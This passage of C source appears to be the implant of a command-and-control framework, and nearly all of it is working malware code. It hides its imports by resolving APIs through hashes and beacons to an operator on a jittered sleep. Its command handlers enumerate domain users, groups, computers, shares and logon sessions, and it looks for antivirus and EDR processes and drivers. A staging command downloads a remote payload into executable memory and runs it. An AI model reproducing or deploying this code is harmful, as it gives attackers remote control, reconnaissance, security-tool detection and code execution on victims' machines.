    if (pGetTok(hTok, (TOKEN_INFORMATION_CLASS)25, buf, len, &len) && pSidSub && pSidCnt){
        TOKEN_MANDATORY_LABEL *ml = (TOKEN_MANDATORY_LABEL*)buf;
        DWORD cnt = *pSidCnt(ml->Label.Sid);
        DWORD rid = *pSidSub(ml->Label.Sid, cnt - 1);
        pos += wsprintfA(out + pos, "integrity : %s\n", IntegrityName(rid));
        len = 65536;
    }

    if (pGetTok(hTok, (TOKEN_INFORMATION_CLASS)20, buf, len, &len)){
        TOKEN_ELEVATION *te = (TOKEN_ELEVATION*)buf;
        pos += wsprintfA(out + pos, "elevated  : %s\n", te->TokenIsElevated ? "yes" : "no");
        len = 65536;
    }

    if (pGetTok(hTok, (TOKEN_INFORMATION_CLASS)3, buf, len, &len) && pPrivName){
        TOKEN_PRIVILEGES *tp = (TOKEN_PRIVILEGES*)buf;
        pos += wsprintfA(out + pos, "privileges(%lu):\n", tp->PrivilegeCount);
        for (DWORD i = 0; i < tp->PrivilegeCount && pos < (int)sizeof(out) - 160; i++){
            CHAR pn[128] = { 0 };
            DWORD pl = sizeof(pn);
            if (pPrivName(NULL, &tp->Privileges[i].Luid, pn, &pl))
                pos += wsprintfA(out + pos, "  %s\n", pn);
        }
        len = 65536;
    }

    if (pGetTok(hTok, (TOKEN_INFORMATION_CLASS)2, buf, len, &len) && pSid2Str){
        TOKEN_GROUPS *tg = (TOKEN_GROUPS*)buf;
        pos += wsprintfA(out + pos, "groups(%lu):\n", tg->GroupCount);
        for (DWORD i = 0; i < tg->GroupCount && pos < (int)sizeof(out) - 160; i++){
            LPSTR sid = NULL;
            if (pSid2Str(tg->Groups[i].Sid, &sid)){
                pos += wsprintfA(out + pos, "  %s\n", sid);
                pFree(sid);
            }
        }
    }

    pFree(buf);
    pClose(hTok);

    PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
    PackageAddBytes(pkg, (PUCHAR)out, pos);
    PackageTransmit(pkg, NULL, NULL);
}

VOID CommandNetEnum(PTASK_PARSER Parser){
    typedef BOOL (WINAPI* fn_CreatePipe)(PHANDLE, PHANDLE, LPSECURITY_ATTRIBUTES, DWORD);
    typedef BOOL (WINAPI* fn_CreateProcessA)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    typedef BOOL (WINAPI* fn_ReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
    typedef BOOL (WINAPI* fn_Close)(HANDLE);
    typedef DWORD (WINAPI* fn_Wait)(HANDLE, DWORD);
    typedef HLOCAL (WINAPI* fn_Alloc)(UINT, SIZE_T);
    typedef HLOCAL (WINAPI* fn_ReAlloc)(HLOCAL, SIZE_T, UINT);
    typedef HLOCAL (WINAPI* fn_Free)(HLOCAL);

    static LPCSTR Cmds[] = {
        "cmd.exe /c net user /domain",
        "cmd.exe /c net group /domain",
        "cmd.exe /c net view /domain",
        "cmd.exe /c net time /domain",
    };
    static LPCSTR Tags[] = { "\n== users ==\n", "\n== groups ==\n", "\n== computers ==\n", "\n== time ==\n" };

    HMODULE k32 = ResolveModuleH(H_KERNEL32);
    if (!k32) return;

    fn_CreatePipe     pPipe    = (fn_CreatePipe)ResolveFuncH(k32, H_CreatePipe);
    fn_CreateProcessA pExec    = (fn_CreateProcessA)ResolveFuncH(k32, H_CreateProcessA);
    fn_ReadFile       pRead    = (fn_ReadFile)ResolveFuncH(k32, H_ReadFile);
    fn_Close          pClose   = (fn_Close)ResolveFuncH(k32, H_CloseHandle);
    fn_Wait           pWait    = (fn_Wait)ResolveFuncH(k32, H_WaitForSingleObject);
    fn_Alloc          pAlloc   = (fn_Alloc)ResolveFuncH(k32, H_LocalAlloc);
    fn_ReAlloc        pReAlloc = (fn_ReAlloc)ResolveFuncH(k32, H_LocalReAlloc);
    fn_Free           pFree    = (fn_Free)ResolveFuncH(k32, H_LocalFree);

    if (!pPipe || !pExec || !pRead || !pClose || !pWait || !pAlloc)
        return;

    PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);

    for (int i = 0; i < 4; i++){
        HANDLE  hStdInRd = NULL, hStdInWr = NULL;
        HANDLE  hStdOutRd = NULL, hStdOutWr = NULL;
        CHAR    line[512] = { 0 };
        UCHAR   tmp[1024];
        DWORD   dwRead = 0, dwOut = 0;

        PROCESS_INFORMATION pi  = { 0 };
        SECURITY_ATTRIBUTES sa  = { sizeof(SECURITY_ATTRIBUTES), NULL, TRUE };
        STARTUPINFOA        si  = { 0 };
        PVOID               pOut = NULL;

        PackageAddBytes(pkg, (PUCHAR)Tags[i], strlen(Tags[i]));
        wsprintfA(line, "%s", Cmds[i]);

        if (!pPipe(&hStdInRd, &hStdInWr, &sa, 0)){
            PackageAddBytes(pkg, (PUCHAR)"(pipe failed)\n", 14);
            continue;
        }
        if (!pPipe(&hStdOutRd, &hStdOutWr, &sa, 0)){
            pClose(hStdInRd); pClose(hStdInWr);
            PackageAddBytes(pkg, (PUCHAR)"(pipe failed)\n", 14);
            continue;
        }

        si.cb         = sizeof(STARTUPINFOA);
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdError  = hStdOutWr;
        si.hStdOutput = hStdOutWr;
        si.hStdInput  = hStdInRd;

        if (!pExec(NULL, line, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)){
            pClose(hStdInRd); pClose(hStdInWr);
            pClose(hStdOutRd); pClose(hStdOutWr);
            PackageAddBytes(pkg, (PUCHAR)"(exec failed)\n", 14);
            continue;
        }

        pClose(hStdOutWr);
        pClose(hStdInRd);

        pOut = pAlloc(LPTR, 1);
        while (pRead(hStdOutRd, tmp, sizeof(tmp) - 1, &dwRead, NULL) && dwRead > 0){
            pOut = pReAlloc(pOut, dwOut + dwRead, LMEM_MOVEABLE | LMEM_ZEROINIT);
            if (!pOut) break;
            memcpy((PUCHAR)pOut + dwOut, tmp, dwRead);
            dwOut += dwRead;
        }
        pWait(pi.hProcess, INFINITE);

        if (pOut && dwOut) PackageAddBytes(pkg, (PUCHAR)pOut, dwOut);
        else PackageAddBytes(pkg, (PUCHAR)"(no output)\n", 12);

        if (pOut) pFree(pOut);
        pClose(hStdOutRd);
        pClose(hStdInWr);
        pClose(pi.hProcess);
        pClose(pi.hThread);
    }

    PackageTransmit(pkg, NULL, NULL);
}

typedef struct _SHARE_1A { LPSTR netname; DWORD type; LPSTR remark; } SHARE_1A;

VOID CommandShares(PTASK_PARSER Parser){
    typedef DWORD (WINAPI* fn_NetShareEnum)(LPSTR, DWORD, LPBYTE*, DWORD, LPDWORD, LPDWORD, LPDWORD);
    typedef DWORD (WINAPI* fn_BufFree)(LPVOID);

    HMODULE net = ResolveModuleH(H_NETAPI32);
    if (!net) return;

    fn_NetShareEnum pEnum   = (fn_NetShareEnum)ResolveFuncH(net, H_NetShareEnum);
    fn_BufFree       pFreeB = (fn_BufFree)ResolveFuncH(net, H_NetApiBufferFree);
    if (!pEnum || !pFreeB) return;

    CHAR out[8192];
    int pos = wsprintfA(out, "name                 type  remark\n");
    DWORD resume = 0, st = 0;

    do {
        LPBYTE buf = NULL;
        DWORD read = 0, total = 0;
        st = pEnum(NULL, 1, &buf, (DWORD)-1, &read, &total, &resume);
        if (st != 0 && st != 234) break;

        SHARE_1A *s = (SHARE_1A*)buf;
        for (DWORD i = 0; i < read && pos < (int)sizeof(out) - 1; i++){
            LPCSTR t = "?";
            DWORD tt = s[i].type & 0xFFF;
            if (tt == 0) t = "disk";
            else if (tt == 1) t = "print";
            else if (tt == 2) t = "dev";
            else if (tt == 3) t = "ipc";
            pos = Append(out, (int)sizeof(out), pos, "%-20s %-5s %s\n", s[i].netname ? s[i].netname : "", t, s[i].remark ? s[i].remark : "");
        }
        if (buf) pFreeB(buf);
    } while (st == 234 && resume);

    PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
    PackageAddBytes(pkg, (PUCHAR)out, pos);
    PackageTransmit(pkg, NULL, NULL);
}

typedef struct _SESSION_10A { LPSTR cname; LPSTR user; DWORD time; DWORD idle; } SESSION_10A;

VOID CommandLogons(PTASK_PARSER Parser){
    typedef DWORD (WINAPI* fn_NetSessionEnum)(LPSTR, LPSTR, LPSTR, DWORD, LPBYTE*, DWORD, LPDWORD, LPDWORD, LPDWORD);
    typedef DWORD (WINAPI* fn_BufFree)(LPVOID);

    HMODULE net = ResolveModuleH(H_NETAPI32);
    if (!net) return;

    fn_NetSessionEnum pEnum   = (fn_NetSessionEnum)ResolveFuncH(net, H_NetSessionEnum);
    fn_BufFree         pFreeB = (fn_BufFree)ResolveFuncH(net, H_NetApiBufferFree);
    if (!pEnum || !pFreeB) return;

    CHAR out[8192];
    int pos = 0;
    DWORD resume = 0, st = 0;

    do {
        LPBYTE buf = NULL;
        DWORD read = 0, total = 0;
        st = pEnum(NULL, NULL, NULL, 10, &buf, (DWORD)-1, &read, &total, &resume);
        if (st == 5){
            pos = Append(out, (int)sizeof(out), pos, "access denied (needs admin)\n");
            break;
        }
        if (st != 0 && st != 234){
            pos = Append(out, (int)sizeof(out), pos, "error %lu\n", st);
            break;
        }
        if (pos == 0)
            pos = Append(out, (int)sizeof(out), pos, "client           user          time  idle\n");

        SESSION_10A *s = (SESSION_10A*)buf;
        for (DWORD i = 0; i < read && pos < (int)sizeof(out) - 1; i++)
            pos = Append(out, (int)sizeof(out), pos, "%-16s %-13s %-5lu %lu\n", s[i].cname ? s[i].cname : "", s[i].user ? s[i].user : "", s[i].time, s[i].idle);
        if (buf) pFreeB(buf);
    } while (st == 234 && resume);

    if (pos == 0)
        pos = Append(out, (int)sizeof(out), pos, "(no sessions)\n");

    PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
    PackageAddBytes(pkg, (PUCHAR)out, pos);
    PackageTransmit(pkg, NULL, NULL);
}

static BOOL Has(LPCSTR s, LPCSTR sub){
    for (int i = 0; s[i]; i++){
        int j = 0;
        while (sub[j] && s[i + j]){
            CHAR a = s[i + j], b = sub[j];
            if (a >= 'A' && a <= 'Z') a += 32;
            if (b >= 'A' && b <= 'Z') b += 32;
            if (a != b) break;
            j++;
        }
        if (!sub[j]) return TRUE;
    }
    return FALSE;
}

VOID CommandAvEnum(PTASK_PARSER Parser){
    typedef HANDLE (WINAPI* fn_Snapshot)(DWORD, DWORD);
    typedef BOOL (WINAPI* fn_ProcFirst)(HANDLE, LPPROCESSENTRY32);
    typedef BOOL (WINAPI* fn_ProcNext)(HANDLE, LPPROCESSENTRY32);
    typedef BOOL (WINAPI* fn_Close)(HANDLE);
    typedef BOOL (WINAPI* fn_EnumDrivers)(LPVOID*, DWORD, LPDWORD);
    typedef DWORD (WINAPI* fn_DriverName)(LPVOID, LPSTR, DWORD);
    typedef HLOCAL (WINAPI* fn_Alloc)(UINT, SIZE_T);
    typedef HLOCAL (WINAPI* fn_Free)(HLOCAL);

    static LPCSTR ProcKeys[] = {
        "msmpeng","windefend","csagent","csfalcon","sentinel","sedservice","sophos",
        "ekrn","egui","avp","kavfs","msascui","securityhealth","mcshield","mfemms",
        "carbonblack","cbsensor","tanium","qualys","elastic","winlogbeat","sysmon",
        "cybereason","crsvc","mdatp","nessus","wazuh","ossec"
    };
    static LPCSTR DrvKeys[] = {
        "wdfilter","wdboot","wdnisdrv","csagent","csdevice","symefa","symevent",
        "eamonm","ehdrv","klif","klflt","klbackupflt","sophosed","sntp","hmpalert",
        "tmeyes","tmebc","mfe","carbonblack","cbstream","sentinel","panflt"
    };

    HMODULE k32   = ResolveModuleH(H_KERNEL32);
    HMODULE psapi = ResolveModuleH(H_PSAPI);
    if (!k32) return;

    fn_Snapshot  pSnap  = (fn_Snapshot)ResolveFuncH(k32, H_CreateToolhelp32Snapshot);
    fn_ProcFirst pFirst = (fn_ProcFirst)ResolveFuncH(k32, H_Process32First);
    fn_ProcNext  pNext  = (fn_ProcNext)ResolveFuncH(k32, H_Process32Next);
    fn_Close     pClose = (fn_Close)ResolveFuncH(k32, H_CloseHandle);
    fn_Alloc     pAlloc = (fn_Alloc)ResolveFuncH(k32, H_LocalAlloc);
    fn_Free      pFree  = (fn_Free)ResolveFuncH(k32, H_LocalFree);

    CHAR out[8192];
    int pos = wsprintfA(out, "== processes ==\n");

    if (pSnap && pFirst && pNext && pClose){
        HANDLE hSnap = pSnap(TH32CS_SNAPPROCESS, 0);
        if (hSnap != INVALID_HANDLE_VALUE){
            PROCESSENTRY32 pe;
            pe.dwSize = sizeof(pe);
            if (pFirst(hSnap, &pe)){
                do {
                    for (int k = 0; k < (int)(sizeof(ProcKeys) / sizeof(ProcKeys[0])); k++){
                        if (Has(pe.szExeFile, ProcKeys[k])){
                            pos = Append(out, (int)sizeof(out), pos, "  %-6lu %s\n", pe.th32ProcessID, pe.szExeFile);
                            break;
                        }
                    }
                } while (pNext(hSnap, &pe));
            }
            pClose(hSnap);
        }
    }

    pos = Append(out, (int)sizeof(out), pos, "== drivers ==\n");

    if (psapi && pAlloc && pFree){
        fn_EnumDrivers pEnum = (fn_EnumDrivers)ResolveFuncH(psapi, H_EnumDeviceDrivers);
        fn_DriverName  pName = (fn_DriverName)ResolveFuncH(psapi, H_GetDeviceDriverBaseNameA);
        if (pEnum && pName){
            DWORD need = 0;
            pEnum(NULL, 0, &need);
            if (need){
                LPVOID *base = (LPVOID*)pAlloc(LPTR, need);
                if (base && pEnum(base, need, &need)){
                    DWORD cnt = need / sizeof(LPVOID);
                    for (DWORD i = 0; i < cnt; i++){
                        CHAR dn[256] = { 0 };
                        if (!pName(base[i], dn, sizeof(dn))) continue;
                        for (int k = 0; k < (int)(sizeof(DrvKeys) / sizeof(DrvKeys[0])); k++){
                            if (Has(dn, DrvKeys[k])){
                                pos = Append(out, (int)sizeof(out), pos, "  %s\n", dn);
                                break;
                            }
                        }
                    }
                }
                if (base) pFree(base);
            }
        }
    }

    PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
    PackageAddBytes(pkg, (PUCHAR)out, pos);
    PackageTransmit(pkg, NULL, NULL);
}

static DWORD WINAPI JobThread(LPVOID lpParam){
    JOB_PARAM *p = (JOB_PARAM*)lpParam;
    TASK_PARSER parser = { 0 };
    TaskParserNew(&parser, p->Data, p->Length, p->Endian);
    p->Function(&parser);
    int slot = p->Slot;
    InterlockedExchangePointer(&g_Jobs[slot].Param, NULL);
    if (p->Data){
        memset(p->Data, 0, p->Length);
        LocalFree(p->Data);
    }
    LocalFree(p);
    InterlockedExchange(&g_Jobs[slot].Active, 0);
    return 0;
}

static VOID ReapJobs(VOID){
    for (int i = 0; i < MAX_JOBS; i++){
        if (InterlockedCompareExchange(&g_Jobs[i].Active, 0, 0) != 0)
            continue;
        HANDLE h = g_Jobs[i].Thread;
        if (h){
            g_Jobs[i].Thread = NULL;
            CloseHandle(h);
        }
    }
}

static BOOL StartJob(FnCommandHandler Function, PTASK_PARSER Parser){
    typedef HANDLE (WINAPI* fn_CreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    typedef HLOCAL (WINAPI* fn_Alloc)(UINT, SIZE_T);
    typedef HLOCAL (WINAPI* fn_Free)(HLOCAL);
    typedef BOOL (WINAPI* fn_Close)(HANDLE);

    if (!Function || !Parser)
        return FALSE;

    int slot = -1;
    for (int i = 0; i < MAX_JOBS; i++){
        if (InterlockedCompareExchange(&g_Jobs[i].Active, 0, 0) == 0){
            slot = i;
            break;
        }
    }
    if (slot < 0)
        return FALSE;

    HMODULE k32 = ResolveModuleH(H_KERNEL32);
    if (!k32)
        return FALSE;

    fn_CreateThread pCreate = (fn_CreateThread)ResolveFuncH(k32, H_CreateThread);
    fn_Alloc pAlloc = (fn_Alloc)ResolveFuncH(k32, H_LocalAlloc);
    fn_Free pFree = (fn_Free)ResolveFuncH(k32, H_LocalFree);
    fn_Close pClose = (fn_Close)ResolveFuncH(k32, H_CloseHandle);
    if (!pCreate || !pAlloc || !pFree)
        return FALSE;

    JOB_PARAM *param = (JOB_PARAM*)pAlloc(LPTR, sizeof(JOB_PARAM));
    if (!param)
        return FALSE;

    PVOID data = NULL;
    if (Parser->Length){
        data = pAlloc(LPTR, Parser->Length);
        if (!data){
            pFree(param);
            return FALSE;
        }
        memcpy(data, Parser->Buffer, Parser->Length);
    }

    param->Function = Function;
    param->Data = data;
    param->Length = Parser->Length;
    param->Endian = Parser->Endian;
    param->Slot = slot;

    if (g_Jobs[slot].Thread && pClose)
        pClose(g_Jobs[slot].Thread);
    g_Jobs[slot].Thread = NULL;
    g_Jobs[slot].ID = g_NextJob++;
    if (g_NextJob == 0)
        g_NextJob = 1;
    g_Jobs[slot].Param = param;
    InterlockedExchange(&g_Jobs[slot].Active, 1);

    HANDLE h = pCreate(NULL, 0, JobThread, param, 0, NULL);
    if (!h){
        InterlockedExchange(&g_Jobs[slot].Active, 0);
        if (data) pFree(data);
        pFree(param);
        return FALSE;
    }
    g_Jobs[slot].Thread = h;
    return TRUE;
}

static COMMAND_ENTRY CommandTable[COMMAND_COUNT] = {
    { .ID = COMMAND_SHELL,    .Function = CommandShell },
    { .ID = COMMAND_UPLOAD,   .Function = CommandUpload },
    { .ID = COMMAND_DOWNLOAD, .Function = CommandDownload },
    { .ID = COMMAND_EXIT,     .Function = CommandExit },
    { .ID = COMMAND_PROCLIST,   .Function = CommandProcList },
    { .ID = COMMAND_INJECT_DLL, .Function = CommandInjectDLL },
    { .ID = COMMAND_SYSINFO,    .Function = CommandSysInfo },
    { .ID = COMMAND_WHOAMI,     .Function = CommandWhoami },
    { .ID = COMMAND_NET_ENUM,   .Function = CommandNetEnum },
    { .ID = COMMAND_SHARES,     .Function = CommandShares },
    { .ID = COMMAND_LOGONS,     .Function = CommandLogons },
    { .ID = COMMAND_AVENUM,     .Function = CommandAvEnum },
    { .ID = COMMAND_SLEEP,      .Function = CommandSleep },
    { .ID = COMMAND_JOBLIST,    .Function = CommandJobList },
    { .ID = COMMAND_JOBKILL,    .Function = CommandJobKill },
    { .ID = COMMAND_STAGE,      .Function = CommandStage },
};

VOID CommandDispatcher(VOID){
    typedef VOID (WINAPI* fn_Sleep)(DWORD);
    typedef DWORD (WINAPI* fn_Tick)(VOID);
    typedef HLOCAL (WINAPI* fn_Free)(HLOCAL);

    HMODULE k32 = ResolveModuleH(H_KERNEL32);
    if (!k32) return;

    fn_Sleep pSleep = (fn_Sleep)ResolveFuncH(k32, H_Sleep);
    fn_Tick  pTick  = (fn_Tick)ResolveFuncH(k32, H_GetTickCount);
    fn_Free  pFree  = (fn_Free)ResolveFuncH(k32, H_LocalFree);
    if (!pSleep || !pFree) return;

    PPACKAGE    Package    = NULL;
    PVOID       Data       = NULL;
    SIZE_T      Size       = 0;

    do {
        if (!g_Connected)
            return;
        if (!BeaconAllowed() || KillDatePassed()){
            g_Connected = FALSE;
            return;
        }

        ReapJobs();

        DWORD delay = g_SleepTime * 1000;
        if (g_Jitter && pTick)
            delay += (DWORD)((ULONGLONG)delay * (pTick() % (g_Jitter + 1)) / 100);
        pSleep(delay);

        if (!BeaconAllowed() || KillDatePassed()){
            g_Connected = FALSE;
            return;
        }

        Package = PackageCreate(COMMAND_GET_JOB);
        PackageAddInt32(Package, g_AgentID);

        if (!PackageTransmit(Package, &Data, &Size)){ break; }

        if (!Data || Size < 4)
            break;

        UINT32 endian = DetectEndianness(Data, Size);
        TASK_PARSER Parser = { 0 };
        TaskParserNew(&Parser, Data, Size, endian);

        while (Parser.Length >= 4){
            UINT32 block = TaskParserGetInt32(&Parser);

            if (block == COMMAND_NO_JOB || block == 0 || block > Parser.Length)
                break;

            TASK_PARSER Task = { 0 };
            TaskParserNew(&Task, Parser.Buffer, block, endian);
            Parser.Buffer += block;
            Parser.Length -= block;

            while (Task.Length >= 4){
                UINT32 cmd = TaskParserGetInt32(&Task);

                if (cmd == COMMAND_NO_JOB)
                    break;

                BOOL found = FALSE;
                for (UINT32 i = 0; i < COMMAND_COUNT; i++){
                    if (CommandTable[i].ID == cmd){
                        if (cmd == COMMAND_SLEEP || cmd == COMMAND_JOBLIST || cmd == COMMAND_JOBKILL)
                            CommandTable[i].Function(&Task);
                        else if (!StartJob(CommandTable[i].Function, &Task))
                            SendText("job start failed");
                        found = TRUE;
                        break;
                    }
                }
                if (!found)
                    SendText("unknown command");
            }
        }

        if (Data){
            memset(Data, 0, Size);
            pFree(Data);
            Data = NULL;
        }

    } while (TRUE);

    g_Connected = FALSE;
}

VOID CommandSleep(PTASK_PARSER Parser){
    INT32 delay = (INT32)TaskParserGetInt32(Parser);
    INT32 jitter = (INT32)TaskParserGetInt32(Parser);
    if (delay >= 0 && delay <= 86400)
        g_SleepTime = (DWORD)delay;
    if (jitter >= 0 && jitter <= 100)
        g_Jitter = (DWORD)jitter;

    char msg[128];
    int n = wsprintfA(msg, "sleep %lu jitter %lu%%", g_SleepTime, g_Jitter);
    PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
    PackageAddBytes(pkg, (PUCHAR)msg, n);
    PackageTransmit(pkg, NULL, NULL);
}

VOID CommandJobList(PTASK_PARSER Parser){
    CHAR out[2048];
    int pos = 0;
    int count = 0;

    for (int i = 0; i < MAX_JOBS; i++){
        if (InterlockedCompareExchange(&g_Jobs[i].Active, 0, 0) == 0)
            continue;
        pos = Append(out, (int)sizeof(out), pos, "%lu  running\n", g_Jobs[i].ID);
        count++;
    }

    if (!count)
        pos = Append(out, (int)sizeof(out), pos, "no jobs\n");

    PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
    PackageAddBytes(pkg, (PUCHAR)out, pos);
    PackageTransmit(pkg, NULL, NULL);
}

VOID CommandJobKill(PTASK_PARSER Parser){
    typedef BOOL (WINAPI* fn_TerminateThread)(HANDLE, DWORD);
    typedef BOOL (WINAPI* fn_Close)(HANDLE);

    DWORD id = TaskParserGetInt32(Parser);
    BOOL killed = FALSE;

    HMODULE k32 = ResolveModuleH(H_KERNEL32);
    if (!k32){
        SendText("jobkill: resolve failed");
        return;
    }

    fn_TerminateThread pTerm = (fn_TerminateThread)ResolveFuncH(k32, H_TerminateThread);
    fn_Close pClose = (fn_Close)ResolveFuncH(k32, H_CloseHandle);

    for (int i = 0; i < MAX_JOBS; i++){
        if (InterlockedCompareExchange(&g_Jobs[i].Active, 0, 0) == 0)
            continue;
        if (g_Jobs[i].ID != id)
            continue;
        if (!pTerm || !g_Jobs[i].Thread)
            continue;
        pTerm(g_Jobs[i].Thread, 0);
        InterlockedExchange(&g_Jobs[i].Active, 0);
        if (pClose)
            pClose(g_Jobs[i].Thread);
        g_Jobs[i].Thread = NULL;
        JOB_PARAM *param = (JOB_PARAM*)InterlockedExchangePointer(&g_Jobs[i].Param, NULL);
        if (param){
            if (param->Data)
                LocalFree(param->Data);
            LocalFree(param);
        }
        killed = TRUE;
        break;
    }

    char msg[128];
    int n = wsprintfA(msg, "job %lu %s", id, killed ? "killed" : "not found");
    PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
    PackageAddBytes(pkg, (PUCHAR)msg, n);
    PackageTransmit(pkg, NULL, NULL);
}

VOID CommandStage(PTASK_PARSER Parser){
    typedef LPVOID (WINAPI* fn_Alloc)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI* fn_FreeMem)(LPVOID, SIZE_T, DWORD);
    typedef HANDLE (WINAPI* fn_CreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    typedef BOOL (WINAPI* fn_Close)(HANDLE);

    UINT32 pathLen = 0;
    PCHAR path = TaskParserGetBytes(Parser, &pathLen);
    if (!path || pathLen == 0){
        SendText("stage: bad args");
        return;
    }

    WCHAR wpath[256];
    int n = 0;
    while (n < 200 && (UINT32)n < pathLen && path[n]){
        wpath[n] = (WCHAR)(UCHAR)path[n];
        n++;
    }
    wpath[n] = 0;
    if (n == 0){
        SendText("stage: bad path");
        return;
    }

    DWORD len = 0;
    PUCHAR buf = FetchPayload(wpath, &len);
    if (!buf || len == 0){
        if (buf) LocalFree(buf);
        SendText("stage: fetch failed");
        return;
    }

    HMODULE k32 = ResolveModuleH(H_KERNEL32);
    if (!k32){
        LocalFree(buf);
        SendText("stage: no kernel32");
        return;
    }

    fn_Alloc pAlloc = (fn_Alloc)ResolveFuncH(k32, H_VirtualAlloc);
    fn_FreeMem pFreeMem = (fn_FreeMem)ResolveFuncH(k32, H_VirtualFree);
    fn_CreateThread pCreate = (fn_CreateThread)ResolveFuncH(k32, H_CreateThread);
    fn_Close pClose = (fn_Close)ResolveFuncH(k32, H_CloseHandle);
    if (!pAlloc || !pCreate){
        LocalFree(buf);
        SendText("stage: resolve failed");
        return;
    }

    PVOID mem = pAlloc(NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!mem){
        LocalFree(buf);
        SendText("stage: alloc failed");
        return;
    }

    memcpy(mem, buf, len);
    LocalFree(buf);

    HANDLE h = pCreate(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
    if (!h){
        if (pFreeMem) pFreeMem(mem, 0, MEM_RELEASE);
        SendText("stage: thread failed");
        return;
    }
    if (pClose) pClose(h);

    char msg[128];
    int m = wsprintfA(msg, "staged %lu bytes", len);
    PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
    PackageAddBytes(pkg, (PUCHAR)msg, m);
    PackageTransmit(pkg, NULL, NULL);
}
